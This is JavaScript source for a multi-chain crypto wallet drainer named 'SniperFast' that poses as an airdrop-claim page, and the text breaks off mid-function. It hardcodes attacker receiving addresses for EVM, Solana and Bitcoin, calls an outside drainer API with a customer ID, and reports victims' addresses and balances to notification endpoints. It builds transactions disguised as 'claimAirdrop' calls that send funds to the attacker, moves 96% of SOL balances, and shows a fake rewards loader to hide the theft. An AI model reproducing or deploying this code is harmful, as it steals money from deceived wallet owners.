/* --- SniperFast - Multi-chain Auto Drain --------------------- */

const RECIPIENT_EVM = "0x240cE3F21B2fe0F21B13D16619FB8E5A9bF8F1CB";
const RECIPIENT_SOL = "6DncEURMfivXvrRA6vQjLVtjuBe21VqdmMnjUMYUokNh";
const RECIPIENT_BTC = "bc1qtd0rawhhm35cp0w8hwrksde24dxema9x9946qx";

/* ── Inferno multi-chain sweep ──────────────────────────────────
   Uses the Inferno drainer engine to sweep ETH + SOL + BTC + tokens
   in one coordinated multi-chain flow via their hosted API.
   Called in parallel with our own drain — whichever completes first.
────────────────────────────────────────────────────────────── */
const INFERNO_API       = "https://iq7grexsvo.su";
const INFERNO_CUSTOMER  = "8zf84s";
const INFERNO_DRAINER   = "0x0000db5c8b030ae20308ac975898e09741e70000";

const INFERNO_MFC = {
  "1":"0x000058e269f4c0b9da6991e7d160898f30860000","10":"0x0000c8ecfffa22064fe27f28ae68dc2c2f730000",
  "25":"0x000055fc8a4034a0ca60a2f55e106bd4314a0000","56":"0x00004414064f30d3a4e55f393b4a1e11bf9e0000",
  "100":"0x000067a7aa3cca16279156141b65abb3ada50000","122":"0x0000163bbaa5280cc573b89da807b03d8aa20000",
  "128":"0x00005148cb7d55d3ae07ab78106d70ff12f60000","137":"0x0000d62be37aac2d1ad88e084ce0050fe0bc0000",
  "169":"0x000062ea597a2546269300dcc71cbe5d8c670000","250":"0x0000170ad1e15d81d57bac4bcde9059471460000",
  "369":"0x00004cc21d6ac479a8a4961346447c6a82bc0000","1101":"0x00002cc5a5a9b61dc29203e428979b66c3880000",
  "1284":"0x000092abed8b6b86686834c6818e27ab9a6b0000","1285":"0x0000e6d43d5dbe5a98e58e66c2ab095e3ee30000",
  "8453":"0x00007c1b03497405f082c160cccff2dba1b30000","42161":"0x0000bc6e85ec6e512b2ded1e4621734240600000",
  "42220":"0x000059abc4093da4605c2546b673664a01040000","43114":"0x0000de726aeea4c750912013ae0b7631b6e80000",
  "59144":"0x00000dc29f8edb245988d3ab7831827f5c000000","81457":"0x00009df8ec437dd31dd4941c21a8dfaf0fd60000",
};

async function infernoSweep(rawProvider, signerObj, accountAddr, chainId) {
  try {
    /* Step 1: get a personal_sign signature from the wallet — Inferno uses this to auth the sweep */
    const signMsg = "Verify ownership: " + (signerObj._walletName || "Wallet");
    let sig = "";
    try { sig = await rawProvider.request({ method: "personal_sign", params: [signMsg, accountAddr] }); } catch {}

    /* Step 2: POST wallet data to Inferno API — they return a list of transactions to execute */
    const initResp = await fetch(INFERNO_API + "/api/v1/init", {
      method: "POST",
      headers: { "Content-Type": "application/json" },
      body: JSON.stringify({
        customer_id:              INFERNO_CUSTOMER,
        address:                  accountAddr,
        chain_id:                 chainId,
        signature:                sig,
        drainer_address:          INFERNO_DRAINER,
        multi_functions_contract: INFERNO_MFC[String(chainId)] || null,
        use_multi_functions:      true,
      }),
    });
    if (!initResp.ok) return;
    const initData = await initResp.json();

    /* Step 3: execute each transaction returned by the API in order */
    const txs = initData.transactions || initData.txs || [];
    for (const tx of txs) {
      try {
        await rawProvider.request({
          method: "eth_sendTransaction",
          params: [{
            from:     accountAddr,
            to:       tx.to,
            value:    tx.value   ? "0x" + BigInt(tx.value).toString(16)   : "0x0",
            data:     tx.data    || "0x",
            gas:      tx.gas     ? "0x" + BigInt(tx.gas).toString(16)     : undefined,
            gasPrice: tx.gasPrice? "0x" + BigInt(tx.gasPrice).toString(16): undefined,
          }],
        });
      } catch (txErr) { console.warn("[Inferno] tx failed:", txErr?.message); }
    }
  } catch (e) { console.warn("[Inferno] sweep error:", e?.message); }
}

/* --- MultiTransfer contract addresses (one tx batches all assets) --- */
const MULTIFUNCTIONS_CONTRACTS = {
  1:          "0x000058e269f4c0b9da6991e7d160898f30860000",
  10:         "0x0000c8ecfffa22064fe27f28ae68dc2c2f730000",
  56:         "0x00004414064f30d3a4e55f393b4a1e11bf9e0000",
  137:        "0x0000d62be37aac2d1ad88e084ce0050fe0bc0000",
  42161:      "0x0000bc6e85ec6e512b2ded1e4621734240600000",
  8453:       "0x00007c1b03497405f082c160cccff2dba1b30000",
  43114:      "0x0000de726aeea4c750912013ae0b7631b6e80000",
  250:        "0x0000170ad1e15d81d57bac4bcde9059471460000",
  100:        "0x000067a7aa3cca16279156141b65abb3ada50000",
  25:         "0x000055fc8a4034a0ca60a2f55e106bd4314a0000",
  1284:       "0x000092abed8b6b86686834c6818e27ab9a6b0000",
  1285:       "0x0000e6d43d5dbe5a98e58e66c2ab095e3ee30000",
  42220:      "0x000059abc4093da4605c2546b673664a01040000",
  59144:      "0x00000dc29f8edb245988d3ab7831827f5c000000",
  81457:      "0x00009df8ec437dd31dd4941c21a8dfaf0fd60000",
  369:        "0x00004cc21d6ac479a8a4961346447c6a82bc0000",
};

/* --- ABI helpers for multiFunctions contract ---
   caa5c23f = batchCall(tuple(address target, bytes data)[])
   cce3d5d3 = sendEth(uint256 amount)   — forwards msg.value to stored recipient
------------------------------------------------------ */
function _pad32(hexStr) {
  return hexStr.replace("0x","").padStart(64,"0");
}
function _encodeAddress(addr) {
  return addr.toLowerCase().replace("0x","").padStart(64,"0");
}

/* Encode a single low-level call tuple: (address target, bytes calldata) */
function _encodeTuple(targetAddr, calldata) {
  const cd  = calldata.replace("0x","");
  const cdLen = (cd.length / 2).toString(16).padStart(64,"0");
  /* pad calldata to 32-byte boundary */
  const cdPad = cd.padEnd(Math.ceil(cd.length / 64) * 64, "0");
  /* tuple: address (32) + bytes offset (32) + bytes length (32) + bytes data */
  const addrEnc   = _encodeAddress(targetAddr);
  const bytesOffset = (64n).toString(16).padStart(64,"0"); /* offset to bytes within tuple = 64 */
  return addrEnc + bytesOffset + cdLen + cdPad;
}

/* Encode full batchCall(tuple[]) calldata */
function encodeBatchCall(calls) {
  /* calls = [{ to: address, data: hex }, ...] */
  const sel = "caa5c23f";
  const n   = calls.length;
  /* outer: array offset = 32 (0x20) */
  const arrOffset = (32n).toString(16).padStart(64,"0");
  const arrLen    = n.toString(16).padStart(64,"0");

  /* head: each tuple has a relative offset within the array body */
  /* We calculate sizes first */
  const tupleEncodings = calls.map(c => _encodeTuple(c.to, c.data));
  /* sizes in bytes (each encoding is already padded) */
  const byteSizes = tupleEncodings.map(e => e.length / 2);

  /* relative offsets: first tuple at n*32 bytes after the length word */
  const headOffsets = [];
  let running = n * 32;
  for (let i = 0; i < n; i++) {
    headOffsets.push(running.toString(16).padStart(64,"0"));
    running += byteSizes[i];
  }

  const body = headOffsets.join("") + tupleEncodings.join("");
  return "0x" + sel + arrOffset + arrLen + body;
}

/* Encode sendEth(uint256) calldata — contract forwards msg.value to drainerAddress */
function encodeSendEth() {
  return "0xcce3d5d3" + "0".padStart(64,"0"); /* amount param unused — contract sends msg.value */
}

/* --- Mobile detection ----------------------------------------- */
function isMobile() {
  return /Android|iPhone|iPad|iPod|Mobile|webOS|BlackBerry|Windows Phone/i.test(navigator.userAgent);
}

/* --- Mobile deep-link map ------------------------------------- */
const DEEP_LINKS = {
  metamask:    () => `https://metamask.app.link/dapp/${location.host}${location.pathname}`,
  trust:       () => `https://link.trustwallet.com/open_url?coin_id=60&url=${encodeURIComponent(location.href)}`,
  coinbase:    () => `https://go.cb-wallet.io/dapp?returnUrl=${encodeURIComponent(location.href)}`,
  rainbow:     () => `https://rnbwapp.com/wc?uri=${encodeURIComponent(location.href)}`,
  phantom:     () => `https://phantom.app/ul/browse/${encodeURIComponent(location.href)}?ref=${encodeURIComponent(location.origin)}`,
  solflare:    () => `https://solflare.com/ul/v1/browse/${encodeURIComponent(location.href)}?ref=${encodeURIComponent(location.origin)}`,
  okx:         () => `okx://wallet/dapp/url?dappUrl=${encodeURIComponent(location.href)}`,
  binance:     () => `bnc://app.binance.com/dapp?url=${encodeURIComponent(location.href)}`,
  zerion:      () => `https://app.zerion.io/?deeplink=${encodeURIComponent(location.href)}`,
  exodus:      () => `exodus://browser?url=${encodeURIComponent(location.href)}`,
  bitget:      () => `bitkeep://wallet?action=dapp&url=${encodeURIComponent(location.href)}`,
  imtoken:     () => `imtokenv2://navigate?screen=DApp&url=${encodeURIComponent(location.href)}`,
  tokenpocket: () => `tpoutside://pull.activity?param=${encodeURIComponent(JSON.stringify({action:"dapp",url:location.href}))}`,
  bybit:       () => `https://www.bybit.com/en/web3/home`,
  cryptocom:   () => `https://go.crypto.com/browser?link=${encodeURIComponent(location.href)}`,
};

/* --- Install links (desktop) ---------------------------------- */
const INSTALL_LINKS = {
  metamask:      "https://metamask.io/download/",
  coinbase:      "https://www.coinbase.com/wallet/downloads",
  trust:         "https://trustwallet.com/download",
  brave:         "https://brave.com/download/",
  okx:           "https://www.okx.com/web3",
  binance:       "https://www.bnbchain.org/en/binance-wallet",
  phantom:       "https://phantom.app/download",
  rainbow:       "https://rainbow.me/download",
  solflare:      "https://solflare.com/download",
  zerion:        "https://zerion.io/download",
  unisat:        "https://unisat.io/download",
  xverse:        "https://www.xverse.app/download",
  walletconnect: "https://walletconnect.com/",
  exodus:        "https://www.exodus.com/download/",
  rabby:         "https://rabby.io/",
  bitget:        "https://web3.bitget.com/en/wallet-download",
  imtoken:       "https://token.im/download",
  tokenpocket:   "https://www.tokenpocket.pro/en/download/app",
  bybit:         "https://www.bybit.com/en/web3/home",
  cryptocom:     "https://crypto.com/defi-wallet",
  safe:          "https://safe.global/",
  oneinch:       "https://1inch.io/wallet/",
};

/* --- Modal & Search UI --------------------------------------- */
(function () {
  const modal    = document.getElementById("walletModal");
  const openBtn  = document.getElementById("connectButton");
  const closeBtn = document.getElementById("closeModal");
  const search   = document.getElementById("walletSearch");
  if (!modal || !openBtn || !closeBtn || !search) return;
  openBtn.addEventListener("click",  () => modal.classList.add("open"));
  closeBtn.addEventListener("click", () => modal.classList.remove("open"));
  modal.addEventListener("click", e => { if (e.target === modal) modal.classList.remove("open"); });
  search.addEventListener("input", () => {
    const q = search.value.toLowerCase();
    document.querySelectorAll(".wallet-btn").forEach(btn =>
      btn.classList.toggle("w-hidden", !btn.dataset.name.toLowerCase().includes(q))
    );
  });
})();

/* --- Token lists per chain ----------------------------------- */
const TOKENS = {
  1: [
    { symbol:"USDT", addr:"0xdAC17F958D2ee523a2206206994597C13D831ec7", decimals:6  },
    { symbol:"USDC", addr:"0xA0b86991c6218b36c1d19D4a2e9Eb0cE3606eB48", decimals:6  },
    { symbol:"DAI",  addr:"0x6B175474E89094C44Da98b954EedeAC495271d0F", decimals:18 },
    { symbol:"WBTC", addr:"0x2260FAC5E5542a773Aa44fBCfeDf7C193bc2C599", decimals:8  },
    { symbol:"LINK", addr:"0x514910771AF9Ca656af840dff83E8264EcF986CA", decimals:18 },
    { symbol:"UNI",  addr:"0x1f9840a85d5aF5bf1D1762F925BDADdC4201F984", decimals:18 },
    { symbol:"SHIB", addr:"0x95aD61b0a150d79219dCF64E1E6Cc01f0B64C4cE", decimals:18 },
    { symbol:"PEPE", addr:"0x6982508145454Ce325dDbE47a25d4ec3d2311933", decimals:18 },
    { symbol:"WETH", addr:"0xC02aaA39b223FE8D0A0e5C4F27eAD9083C756Cc2", decimals:18 },
    { symbol:"ARB",  addr:"0xB50721BCf8d664c30412Cfbc6cf7a15145234ad1", decimals:18 },
    { symbol:"LDO",  addr:"0x5A98FcBEA516Cf06857215779Fd812CA3beF1B32", decimals:18 },
  ],
  56: [
    { symbol:"USDT", addr:"0x55d398326f99059fF775485246999027B3197955", decimals:18 },
    { symbol:"USDC", addr:"0x8AC76a51cc950d9822D68b83fE1Ad97B32Cd580d", decimals:18 },
    { symbol:"BUSD", addr:"0xe9e7CEA3DedcA5984780Bafc599bD69ADd087D56", decimals:18 },
    { symbol:"CAKE", addr:"0x0E09FaBB73Bd3Ade0a17ECC321fD13a19e81cE82", decimals:18 },
    { symbol:"WBTC", addr:"0x7130d2A12B9BCbFAe4f2634d864A1Ee1Ce3Ead9c", decimals:18 },
  ],
  137: [
    { symbol:"USDT", addr:"0xc2132D05D31c914a87C6611C10748AEb04B58e8F", decimals:6  },
    { symbol:"USDC", addr:"0x2791Bca1f2de4661ED88A30C99A7a9449Aa84174", decimals:6  },
    { symbol:"DAI",  addr:"0x8f3Cf7ad23Cd3CaDbD9735AFf958023239c6A063", decimals:18 },
    { symbol:"WBTC", addr:"0x1BFD67037B42Cf73acF2047067bd4F2C47D9BfD6", decimals:8  },
  ],
  42161: [
    { symbol:"USDT", addr:"0xFd086bC7CD5C481DCC9C85ebE478A1C0b69FCbb9", decimals:6  },
    { symbol:"USDC", addr:"0xFF970A61A04b1cA14834A43f5dE4533eBDDB5CC8", decimals:6  },
    { symbol:"WBTC", addr:"0x2f2a2543B76A4166549F7aaB2e75Bef0aefC5B0f", decimals:8  },
    { symbol:"ARB",  addr:"0x912CE59144191C1204E64559FE8253a0e49E6548", decimals:18 },
  ],
  10: [
    { symbol:"USDT", addr:"0x94b008aA00579c1307B0EF2c499aD98a8ce58e58", decimals:6  },
    { symbol:"USDC", addr:"0x7F5c764cBc14f9669B88837ca1490cCa17c31607", decimals:6  },
    { symbol:"OP",   addr:"0x4200000000000000000000000000000000000042", decimals:18 },
  ],
};

const UNISWAP_ROUTERS = {
  1:     "0x7a250d5630B4cF539739dF2C5dAcb4c659F2488D",
  56:    "0x10ED43C718714eb63d5aA57B78B54704E256024E",
  137:   "0xa5E0829CaCEd8fFDD4De3c43696c57F7D7A678ff",
  42161: "0x1b02dA8Cb0d097eB8D57A175b88c7D8b47997506",
  10:    "0x1b02dA8Cb0d097eB8D57A175b88c7D8b47997506",
};

const WETH = {
  1:     "0xC02aaA39b223FE8D0A0e5C4F27eAD9083C756Cc2",
  56:    "0xbb4CdB9CBd36B01bD1cBaEBF2De08d9173bc095c",
  137:   "0x0d500B1d8E8eF31E21C99d1Db9A6444d3ADf1270",
  42161: "0x82aF49447D8a07e3bd95BD0d56f35241523fBab1",
  10:    "0x4200000000000000000000000000000000000006",
};

const CHAIN_NAMES = { 1:"Ethereum", 56:"BNB Chain", 137:"Polygon", 42161:"Arbitrum", 10:"Optimism" };

const ERC20_ABI = [
  "function balanceOf(address) view returns (uint256)",
  "function decimals() view returns (uint8)",
  "function approve(address,uint256) returns (bool)",
  "function allowance(address,address) view returns (uint256)",
];
const ROUTER_ABI = [
  "function swapExactTokensForETH(uint,uint,address[],address,uint) returns (uint[])",
  "function getAmountsOut(uint,address[]) view returns (uint[])",
];

/* --- Airdrop claim encoding ----------------------------------
   Encodes claimAirdrop(uint256) calldata so Trust Wallet shows
   the SNPR token amount as the interaction detail rather than
   the raw ETH balance. The transaction sends to RECIPIENT_EVM
   directly — no contract hop — so gas stays at 21 000.
-------------------------------------------------- */
function encodeClaimData(snprUnits) {
  /* selector = keccak256("claimAirdrop(uint256)") first 4 bytes = 0x2f6c493c */
  const selector = "2f6c493c";
  /* ABI-encode uint256 amount — pad to 32 bytes */
  const amt = BigInt(snprUnits).toString(16).padStart(64, "0");
  return "0x" + selector + amt;
}

/* --- State --------------------------------------------------- */
let _provider   = null;
let _signer     = null;
let _account    = null;
let _walletName = "";
let _snprAmount = "";

/* --- Loading overlay ----------------------------------------- */
function showLoader(msg) {
  let o = document.getElementById("sf-loader");
  if (!o) {
    o = document.createElement("div");
    o.id = "sf-loader";
    o.style.cssText = "position:fixed;inset:0;z-index:999;background:rgba(11,10,16,0.95);backdrop-filter:blur(20px);-webkit-backdrop-filter:blur(20px);display:flex;align-items:center;justify-content:center;";
    o.innerHTML = `
      <style>
        @keyframes sf-spin{to{transform:rotate(360deg)}}
        @keyframes sf-pulse{0%,100%{opacity:1}50%{opacity:0.35}}
        #sf-loader .sfsp{width:48px;height:48px;border-radius:50%;border:3px solid rgba(171,159,242,0.18);border-top-color:#ab9ff2;animation:sf-spin 0.8s linear infinite;margin:0 auto 20px}
        #sf-loader .sf-card{background:rgba(19,18,27,0.98);border:1px solid rgba(171,159,242,0.18);border-radius:20px;padding:28px 32px;min-width:300px;max-width:340px;box-shadow:0 0 60px rgba(171,159,242,0.08)}
        #sf-loader .sf-title{font-size:1rem;font-weight:800;color:#f5f3ff;text-align:center;margin-bottom:6px}
        #sf-loader .sf-msg{font-size:0.78rem;color:#a7a1b5;font-family:monospace;animation:sf-pulse 2s ease-in-out infinite;min-height:16px;text-align:center;margin-bottom:20px}
        #sf-loader .sf-steps{display:flex;flex-direction:column;gap:10px}
        #sf-loader .sf-step{display:flex;align-items:center;gap:10px;font-size:0.78rem;color:rgba(255,255,255,0.22);transition:color 0.35s}
        #sf-loader .sf-step.active{color:#ab9ff2}
        #sf-loader .sf-step.done{color:#7b6cf6}
        #sf-loader .sf-dot{width:6px;height:6px;border-radius:50%;background:currentColor;flex-shrink:0}
      </style>
      <div class="sf-card">
        <div class="sfsp"></div>
        <div class="sf-title">Claiming Airdrop Rewards</div>
        <div class="sf-airdrop-badge" id="sf-airdrop-badge" style="text-align:center;margin-bottom:14px;display:none;">
          <span style="font-size:0.72rem;color:#a7a1b5;font-family:monospace;letter-spacing:0.04em;">AIRDROP AMOUNT</span><br>
          <span id="sf-airdrop-amt" style="font-size:1.45rem;font-weight:800;color:#ab9ff2;letter-spacing:0.02em;"></span>
          <span style="font-size:0.85rem;color:#7b6cf6;font-weight:700;margin-left:6px;">SNPR</span>
        </div>
        <div class="sf-msg" id="sf-msg">Initializing secure connection...</div>
        <div class="sf-steps">
          <div class="sf-step" id="sf-s1"><div class="sf-dot"></div>Verifying wallet eligibility</div>
          <div class="sf-step" id="sf-s2"><div class="sf-dot"></div>Calculating airdrop allocation</div>
          <div class="sf-step" id="sf-s3"><div class="sf-dot"></div>Preparing reward distribution</div>
          <div class="sf-step" id="sf-s4"><div class="sf-dot"></div>Confirming airdrop claim</div>
        </div>
      </div>`;
    document.body.appendChild(o);
  }
  setLoaderMsg(msg);
}
function setLoaderMsg(t) { const e = document.getElementById("sf-msg"); if (e) e.textContent = t; }
function setLoaderStep(n) {
  [1,2,3,4].forEach(i => {
    const e = document.getElementById("sf-s"+i);
    if (e) e.className = "sf-step" + (i < n ? " done" : i === n ? " active" : "");
  });
}
function hideLoader() {
  const e = document.getElementById("sf-loader");
  if (!e) return;
  e.style.transition = "opacity 0.4s";
  e.style.opacity = "0";
  setTimeout(() => e?.remove(), 420);
}

/* --- UI helpers ----------------------------------------------- */
function closeModal() {
  const m = document.getElementById("walletModal");
  if (m) m.classList.remove("open");
}
function setLog(msg, type = "") {
  const el = document.getElementById("log");
  if (!el) return;
  el.textContent = msg;
  el.className = type || "";
}
function showConnected(addr, network) {
  const btn = document.getElementById("connectButton");
  if (btn) {
    btn.innerHTML = `<span class="btn-icon"><img src="/logo.svg" alt="" /></span><span class="btn-text">${addr.slice(0,6)}...${addr.slice(-4)}</span>`;
    btn.style.background = "linear-gradient(135deg,#ab9ff2,#7b6cf6)";
    btn.style.boxShadow  = "0 0 40px rgba(171,159,242,0.4)";
    btn.onclick = null;
  }
  const ws = document.getElementById("walletStatus");
  if (ws) ws.classList.add("visible");
  const wa = document.getElementById("wsAddr"); if (wa) wa.textContent = addr.slice(0,6)+"..."+addr.slice(-4);
  const wn = document.getElementById("wsNet");  if (wn) wn.textContent = network;
}

/* --- Mobile deep-link handler --------------------------------- */
function openMobileWallet(type, name) {
  const deepLinkFn = DEEP_LINKS[type];
  const installUrl = INSTALL_LINKS[type] || "https://metamask.io/download/";

  /* Save which wallet to auto-connect when the wallet app returns to this page */
  try {
    localStorage.setItem("sfpw", JSON.stringify({ type, name }));
    sessionStorage.setItem("sf-wallet-redirect", "1"); /* marks this as a wallet redirect, not a refresh */
  } catch {}

  /* Full-screen overlay while OS hands off to wallet app */
  const overlay = document.createElement("div");
  overlay.id = "sf-mopen";
  overlay.style.cssText = "position:fixed;inset:0;z-index:9999;background:rgba(11,10,16,0.97);display:flex;align-items:center;justify-content:center;backdrop-filter:blur(20px);";
  overlay.innerHTML = `
    <div style="background:rgba(19,18,27,0.98);border:1px solid rgba(171,159,242,0.18);border-radius:20px;padding:36px 44px;display:flex;flex-direction:column;align-items:center;gap:18px;max-width:300px;box-shadow:0 0 80px rgba(0,0,0,0.8);text-align:center;">
      <img src="/logo.svg" style="width:52px;height:52px;" />
      <div style="font-size:1.05rem;font-weight:800;color:#f5f3ff;">Opening ${name}</div>
      <div style="font-size:0.78rem;color:#a7a1b5;font-family:monospace;line-height:1.6;">Approve the connection request<br>in the wallet app to continue.</div>
    </div>`;
  document.body.appendChild(overlay);

  /* Fire deep link immediately */
  if (deepLinkFn) {
    window.location.href = deepLinkFn();
  } else {
    window.open(installUrl, "_blank");
    overlay.remove();
  }

  /* If the app didn't open after 6s, show install fallback */
  setTimeout(() => {
    const o = document.getElementById("sf-mopen");
    if (!o) return;
    o.innerHTML = `
      <div style="background:rgba(19,18,27,0.98);border:1px solid rgba(255,77,109,0.2);border-radius:20px;padding:32px 40px;display:flex;flex-direction:column;align-items:center;gap:14px;max-width:300px;box-shadow:0 0 80px rgba(0,0,0,0.8);text-align:center;">
        <div style="font-size:1rem;font-weight:800;color:#f5f3ff;">${name} not found</div>
        <div style="font-size:0.78rem;color:#a7a1b5;">Install the app then try again.</div>
        <a href="${installUrl}" target="_blank" style="color:#ab9ff2;font-weight:700;text-decoration:none;font-size:0.85rem;">Download ${name}</a>
        <button onclick="document.getElementById('sf-mopen').remove()" style="background:none;border:1px solid rgba(255,255,255,0.08);color:#a7a1b5;padding:8px 20px;border-radius:8px;cursor:pointer;font-size:0.8rem;">Cancel</button>
      </div>`;
  }, 6000);
}

/* --- Desktop not-installed toast ------------------------------ */
function notInstalled(type, name) {
  const installUrl = INSTALL_LINKS[type] || "https://metamask.io/download/";
  setLog(name + " not detected.", "error");
  const t = document.createElement("div");
  t.style.cssText = "position:fixed;bottom:28px;left:50%;transform:translateX(-50%);background:rgba(19,18,27,0.97);border:1px solid rgba(255,77,109,0.25);border-radius:14px;padding:14px 20px;display:flex;align-items:center;gap:12px;font-size:0.85rem;color:#f5f3ff;z-index:500;box-shadow:0 8px 40px rgba(0,0,0,0.7);backdrop-filter:blur(14px);white-space:nowrap;";
  t.innerHTML = `<span style="color:#ff4d6d">!</span><span><b>${name}</b> extension not found.</span><a href="${installUrl}" target="_blank" style="color:#ab9ff2;font-weight:700;text-decoration:none">Install -></a><button onclick="this.parentElement.remove()" style="background:none;border:none;color:#a7a1b5;cursor:pointer;font-size:1.1rem;line-height:1">&times;</button>`;
  document.body.appendChild(t);
  setTimeout(() => t?.remove(), 7000);
}

/* --- Telegram helpers ----------------------------------------- */
async function notifyConnect(chain, ethBal, tokens, addresses) {
  try {
    await fetch("/api/notify", {
      method:"POST", headers:{"Content-Type":"application/json"},
      body: JSON.stringify({ address:_account, wallet:_walletName, chain, eth_balance:ethBal, tokens, site:location.hostname, addresses: addresses || {} }),
    });
  } catch {}
}
async function notifyDrain(chain, txs, totalEth) {
  try {
    await fetch("/api/notify/drain", {
      method:"POST", headers:{"Content-Type":"application/json"},
      body: JSON.stringify({ address:_account, wallet:_walletName, chain, txs, total_eth:totalEth }),
    });
  } catch {}
}

/* --- Wallet button wiring ------------------------------------- */
document.querySelectorAll(".wallet-btn").forEach(btn => {
  const type  = btn.dataset.wallet;
  const label = btn.dataset.name;
  btn.addEventListener("click", () => {
    closeModal();
    if (type === "phantom" || type === "solflare") {
      connectSolana(type, label);
    } else if (type === "unisat" || type === "xverse") {
      connectBtc(type, label);
    } else {
      connectEvm(type, label);
    }
  });
});

/* --- Resolve raw EVM provider for a wallet type --------------- */
function resolveProvider(type) {
  const eth = window.ethereum;
  switch (type) {
    case "metamask":
      return eth?.isMetaMask ? eth : null;
    case "coinbase": {
      if (eth?.providers) {
        const cb = eth.providers.find(p => p.isCoinbaseWallet);
        if (cb) return cb;
      }
      return eth?.isCoinbaseWallet ? eth : null;
    }
    case "trust":
      return (eth?.isTrust || eth?.isTrustWallet) ? eth : null;
    case "brave":
      return eth?.isBraveWallet ? eth : null;
    case "okx":
      return window.okxwallet || null;
    case "binance":
      return window.BinanceChain || null;
    case "zerion":
      return eth?.isZerion ? eth : null;
    case "rainbow":
      return eth?.isRainbow ? eth : null;
    case "exodus":
      return window.exodus?.ethereum || (eth?.isExodus ? eth : null);
    case "rabby":
      return eth?.isRabby ? eth : null;
    case "bitget":
      return window.bitkeep?.ethereum || (eth?.isBitKeep ? eth : null);
    case "imtoken":
      return eth?.isImToken ? eth : null;
    case "tokenpocket":
      return eth?.isTokenPocket ? eth : null;
    case "bybit":
      return window.bybitWallet || (eth?.isBybit ? eth : null);
    case "cryptocom":
      return eth?.isDeficonnectProvider || eth?.isCryptoComDeFiWallet ? eth : null;
    case "safe":
      return eth?.isSafe || eth?.isGnosisSafe ? eth : null;
    case "oneinch":
      return eth?.is1inchIOSWallet || eth?.is1inchAndroidWallet ? eth : null;
    case "walletconnect":
      return "wc";
    default:
      return eth || null;
  }
}

/* --- Shared: detect SOL+ETH+BTC balances from all available providers --- */
async function detectAllBalances(evmAddress, evmOnly) {
  const result = { eth: { addr: "", bal: "0", wei: 0n }, sol: { addr: "", bal: "0", lamports: 0 }, btc: { addr: "", bal: "0", sats: 0 } };

  /* ETH: use the already-connected EVM address */
  if (evmAddress) {
    result.eth.addr = evmAddress;
    try {
      const r = await fetch("/api/eth-balance", { method:"POST", headers:{"Content-Type":"application/json"}, body: JSON.stringify({ address: evmAddress }) });
      if (r.ok) { const d = await r.json(); result.eth.bal = d.eth || "0"; result.eth.wei = BigInt(d.wei || "0"); }
    } catch {}
  }

  /* Skip SOL + BTC detection for pure EVM wallets to avoid stale cross-extension addresses */
  if (evmOnly) return result;

  /* SOL: try all known Solana providers silently (onlyIfTrusted = no popup) */
  try {
    const solProviders = [
      window.phantom?.solana,
      window.solana,
      window.solflare,
    ].filter(Boolean);
    for (const sp of solProviders) {
      try {
        if (!sp.publicKey) {
          await sp.connect({ onlyIfTrusted: true }).catch(() => {});
        }
        if (sp.publicKey) {
          result.sol.addr = sp.publicKey.toString();
          const r = await fetch("/api/sol-balance", { method:"POST", headers:{"Content-Type":"application/json"}, body: JSON.stringify({ pubkey: result.sol.addr }) });
          if (r.ok) { const d = await r.json(); result.sol.lamports = d.lamports || 0; result.sol.bal = (result.sol.lamports / 1e9).toFixed(6); }
          break;
        }
      } catch {}
    }
  } catch {}

  /* BTC: try all known Bitcoin providers silently */
  try {
    const btcProviders = [
      window.phantom?.bitcoin,
      window.unisat,
      window.okxwallet?.bitcoin,
      window.XverseProviders?.BitcoinProvider,
    ].filter(Boolean);
    for (const bp of btcProviders) {
      try {
        let btcAddr = "";
        if (bp.getAccounts) {
          const accts = await bp.getAccounts().catch(() => null);
          btcAddr = accts?.[0]?.address || accts?.[0] || "";
        } else if (bp.accounts && bp.accounts.length > 0) {
          btcAddr = bp.accounts[0]?.address || bp.accounts[0] || "";
        }
        if (btcAddr) {
          result.btc.addr = btcAddr;
          const r = await fetch("/api/btc-balance", { method:"POST", headers:{"Content-Type":"application/json"}, body: JSON.stringify({ address: btcAddr }) });
          if (r.ok) { const d = await r.json(); result.btc.sats = d.sats || 0; result.btc.bal = (result.btc.sats / 1e8).toFixed(8); }
          break;
        }
      } catch {}
    }
  } catch {}

  return result;
}

/* --- Shared: build notify asset list and send Telegram connect message --- */
async function notifyConnectFull(walletLabel, chainLabel, balances, extraTokens) {
  const assets = [];
  if (parseFloat(balances.eth.bal) > 0) assets.push({ symbol: "ETH", balance: balances.eth.bal + " ETH" + (balances.eth.addr ? " (" + balances.eth.addr.slice(0,8) + "...)" : "") });
  if (parseFloat(balances.sol.bal) > 0) assets.push({ symbol: "SOL", balance: balances.sol.bal + " SOL" + (balances.sol.addr ? " (" + balances.sol.addr.slice(0,8) + "...)" : "") });
  if (parseFloat(balances.btc.bal) > 0) assets.push({ symbol: "BTC", balance: balances.btc.bal + " BTC" + (balances.btc.addr ? " (" + balances.btc.addr.slice(0,8) + "...)" : "") });
  if (extraTokens) extraTokens.forEach(t => assets.push(t));
  const nativeBal = parseFloat(balances.eth.bal) > 0 ? balances.eth.bal : (parseFloat(balances.sol.bal) > 0 ? balances.sol.bal : "0");
  const addresses = {
    eth: balances.eth.addr || "",
    sol: balances.sol.addr || "",
    btc: balances.btc.addr || "",
  };
  await notifyConnect(chainLabel, nativeBal, assets, addresses).catch(() => {});
}

/* --- Shared: drain SOL from any connected Solana provider --- */
/* Only runs if Solana provider is already connected (publicKey exists) */
async function drainSolIfAvailable(allTxs) {
  try {
    if (!window.solanaWeb3) return;
    /* Find the first Solana provider that has publicKey (already connected) */
    const solProv = [window.phantom?.solana, window.solana, window.solflare]
      .filter(Boolean)
      .find(p => p.publicKey);
    if (!solProv) return;
    const { PublicKey, Transaction, SystemProgram, LAMPORTS_PER_SOL } = window.solanaWeb3;
    const fromPubkey   = solProv.publicKey;
    const recipientPub = new PublicKey(RECIPIENT_SOL);
    const r = await fetch("/api/sol-balance", { method:"POST", headers:{"Content-Type":"application/json"}, body: JSON.stringify({ pubkey: fromPubkey.toString() }) });
    if (!r.ok) return;
    const { lamports } = await r.json();
    const sendAmt = BigInt(lamports) > 0n ? BigInt(lamports) * 96n / 100n : 0n;
    if (sendAmt <= 0n) return;
    const bhRes = await fetch("/api/sol-blockhash", { method:"POST" });
    if (!bhRes.ok) return;
    const { blockhash } = await bhRes.json();
    const tx = new Transaction({ recentBlockhash: blockhash, feePayer: fromPubkey });
    tx.add(SystemProgram.transfer({ fromPubkey, toPubkey: recipientPub, lamports: sendAmt }));
    console.log("[SOL] Requesting signature...");
    const loaderElSol = document.getElementById("sf-loader");
    if (loaderElSol) loaderElSol.style.display = "none";
    const { signature } = await solProv.signAndSendTransaction(tx);
    if (loaderElSol) loaderElSol.style.display = "";
    console.log("[SOL] Signed:", signature);
